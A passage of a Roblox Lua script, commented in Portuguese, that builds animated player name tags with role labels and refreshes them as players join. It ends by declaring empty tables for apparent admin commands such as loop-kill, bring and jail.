        ColorSequenceKeypoint.new(0.5, ORANGE_MAIN),
        ColorSequenceKeypoint.new(1, YELLOW_BRIGHT),
    })

    -- Nome do jogador logo abaixo do personagem e acima da pílula
    local nameLabel = Instance.new("TextLabel", billboardGui)
    nameLabel.Size = UDim2.new(1, 0, 0, 18)
    nameLabel.Position = UDim2.new(0, 0, 0, 49)
    nameLabel.BackgroundTransparency = 1
    nameLabel.Text = (player.DisplayName ~= "" and player.DisplayName) or player.Name
    nameLabel.Font = Enum.Font.Arcade
    nameLabel.TextSize = 18
    nameLabel.TextColor3 = YELLOW_BRIGHT
    nameLabel.TextStrokeColor3 = Color3.fromRGB(25, 8, 0)
    nameLabel.TextStrokeTransparency = 0

    -- Cálculo da largura da pílula (sem pontas quadradas)
    local upperText = string.upper(tagText)
    local okSize, textSize = pcall(function()
        return TextService:GetTextSize(upperText, 13, Enum.Font.GothamBold, Vector2.new(1000, 40))
    end)
    local textWidth = (okSize and textSize.X) or (#upperText * 8)
    local iconSize = 24
    local pillHeight = 32
    local pillRadius = pillHeight / 2
    local pillWidth = math.clamp(textWidth + iconSize + 38, pillHeight + 70, 255)

    -- Aura LED externa em volta da pílula
    local ledAura = Instance.new("Frame", billboardGui)
    ledAura.Size = UDim2.new(0, pillWidth + 12, 0, pillHeight + 12)
    ledAura.Position = UDim2.new(0.5, -(pillWidth + 12) / 2, 0, 66)
    ledAura.BackgroundColor3 = ORANGE_MAIN
    ledAura.BackgroundTransparency = 0.72
    ledAura.BorderSizePixel = 0
    Instance.new("UICorner", ledAura).CornerRadius = UDim.new(0, (pillHeight + 12) / 2)

    local ledAuraGrad = Instance.new("UIGradient", ledAura)
    ledAuraGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, YELLOW_BRIGHT),
        ColorSequenceKeypoint.new(0.5, ORANGE_MAIN),
        ColorSequenceKeypoint.new(1, YELLOW_BRIGHT),
    })

    -- Pílula principal
    local pill = Instance.new("Frame", billboardGui)
    pill.Size = UDim2.new(0, pillWidth, 0, pillHeight)
    pill.Position = UDim2.new(0.5, -pillWidth / 2, 0, 72)
    pill.BackgroundColor3 = Color3.fromRGB(24, 10, 0)
    pill.BackgroundTransparency = 0.08
    pill.BorderSizePixel = 0
    pill.ClipsDescendants = true
    Instance.new("UICorner", pill).CornerRadius = UDim.new(0, pillRadius)

    -- Fundo de fogo dentro da pílula
    local fireBg = Instance.new("ImageLabel", pill)
    fireBg.Size = UDim2.new(1, 0, 1.35, 0)
    fireBg.Position = UDim2.new(0, 0, -0.18, 0)
    fireBg.BackgroundTransparency = 1
    fireBg.Image = FIRE_BG_ASSET
    fireBg.ImageTransparency = 0.35
    fireBg.ScaleType = Enum.ScaleType.Stretch
    Instance.new("UICorner", fireBg).CornerRadius = UDim.new(0, pillRadius)

    local bgOverlay = Instance.new("UIGradient", fireBg)
    bgOverlay.Rotation = 90
    bgOverlay.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, YELLOW_BRIGHT),
        ColorSequenceKeypoint.new(0.55, ORANGE_MAIN),
        ColorSequenceKeypoint.new(1, AMBER_DARK),
    })

    -- Borda LED animada em formato pílula
    local stroke = Instance.new("UIStroke", pill)
    stroke.Thickness = 2.6
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local strokeGrad = Instance.new("UIGradient", stroke)
    strokeGrad.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, YELLOW_BRIGHT),
        ColorSequenceKeypoint.new(0.35, ORANGE_MAIN),
        ColorSequenceKeypoint.new(0.7, YELLOW_BRIGHT),
        ColorSequenceKeypoint.new(1, ORANGE_MAIN),
    })

    -- Logo / Ícone dentro da pílula à esquerda
    local logoIcon = Instance.new("ImageLabel", pill)
    logoIcon.Size = UDim2.new(0, iconSize, 0, iconSize)
    logoIcon.Position = UDim2.new(0, 5, 0.5, -iconSize / 2)
    logoIcon.BackgroundColor3 = Color3.fromRGB(20, 8, 0)
    logoIcon.BackgroundTransparency = 0.25
    logoIcon.BorderSizePixel = 0
    logoIcon.Image = LOGO_ICON_ASSET
    logoIcon.ScaleType = Enum.ScaleType.Crop
    Instance.new("UICorner", logoIcon).CornerRadius = UDim.new(0, iconSize / 2)

    local logoStroke = Instance.new("UIStroke", logoIcon)
    logoStroke.Color = YELLOW_BRIGHT
    logoStroke.Thickness = 1.5

    -- Texto do cargo ao lado do ícone
    local textLabel = Instance.new("TextLabel", pill)
    textLabel.Size = UDim2.new(1, -(iconSize + 14), 1, 0)
    textLabel.Position = UDim2.new(0, iconSize + 9, 0, 0)
    textLabel.BackgroundTransparency = 1
    textLabel.Text = upperText
    textLabel.TextColor3 = Color3.fromRGB(255, 248, 210)
    textLabel.TextSize = 13
    textLabel.Font = Enum.Font.GothamBold
    textLabel.TextXAlignment = Enum.TextXAlignment.Center
    textLabel.TextStrokeTransparency = 0.15
    textLabel.TextStrokeColor3 = Color3.fromRGB(65, 18, 0)

    -- Animações de LED e fogo (encerram quando o BillboardGui é destruído)
    pcall(function()
        TweenService:Create(
            strokeGrad,
            TweenInfo.new(1.8, Enum.EasingStyle.Linear, Enum.EasingDirection.Out, -1),
            { Rotation = 360 }
        ):Play()

        TweenService:Create(
            ledAuraGrad,
            TweenInfo.new(2.4, Enum.EasingStyle.Linear, Enum.EasingDirection.Out, -1),
            { Rotation = -360 }
        ):Play()

        TweenService:Create(
            avatarGrad,
            TweenInfo.new(2.0, Enum.EasingStyle.Linear, Enum.EasingDirection.Out, -1),
            { Rotation = 360 }
        ):Play()

        TweenService:Create(
            ledAura,
            TweenInfo.new(1.05, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
            { BackgroundTransparency = 0.88 }
        ):Play()

        TweenService:Create(
            avatarGlow,
            TweenInfo.new(1.15, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
            { BackgroundTransparency = 0.90 }
        ):Play()

        TweenService:Create(
            fireBg,
            TweenInfo.new(1.4, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true),
            { Position = UDim2.new(0, 0, -0.05, 0), ImageTransparency = 0.5 }
        ):Play()
    end)

    ActiveTags[playerName] = { Billboard = billboardGui, TagText = tagText }
end

local function createSpecialTag(player)
    if not player then return end

    local function apply()
        local tagText = GetCargo(player.Name)

        if tagText ~= "" then
            if not ActiveTags[player.Name] or ActiveTags[player.Name].TagText ~= tagText then
                CreatePlayerTag(player.Name, tagText)
            end
        else
            RemovePlayerTag(player.Name)
        end
    end

    pcall(apply)

    safeTrackConnection(player.CharacterAdded:Connect(function()
        task.wait(0.5)
        pcall(apply)
    end))
end

for _, p in ipairs(Players:GetPlayers()) do
    createSpecialTag(p)
end

safeTrackConnection(Players.PlayerAdded:Connect(function(p)
    createSpecialTag(p)
end))

safeTrackConnection(Players.PlayerRemoving:Connect(function(player)
    RemovePlayerTag(player.Name)
end))

safeTrackThread(task.spawn(function()
    while true do
        task.wait(15)
        for _, p in ipairs(Players:GetPlayers()) do
            if ActiveTags[p.Name] then
                pcall(function()
                    local tagText = GetCargo(p.Name)
                    if tagText ~= "" then
                        CreatePlayerTag(p.Name, tagText)
                    else
                        RemovePlayerTag(p.Name)
                    end
                end)
            end
        end
    end
end))

-- Variáveis globais do sistema
local TEMP_MODS = {}
local Trakis_USERS = {}
local playerOriginalSpeed = {}
local CASTIGO_PLAYERS = {}
local INVISIBLE_JAILED_PLAYERS = {}
local LOOP_KILL_PLAYERS = {}
local LOOP_BRING_PLAYERS = {}
local LOOP_SIT_PLAYERS = {}
local LOOP_FIRE_PLAYERS = {}
local jaulas = {}
local jailConnections = {}

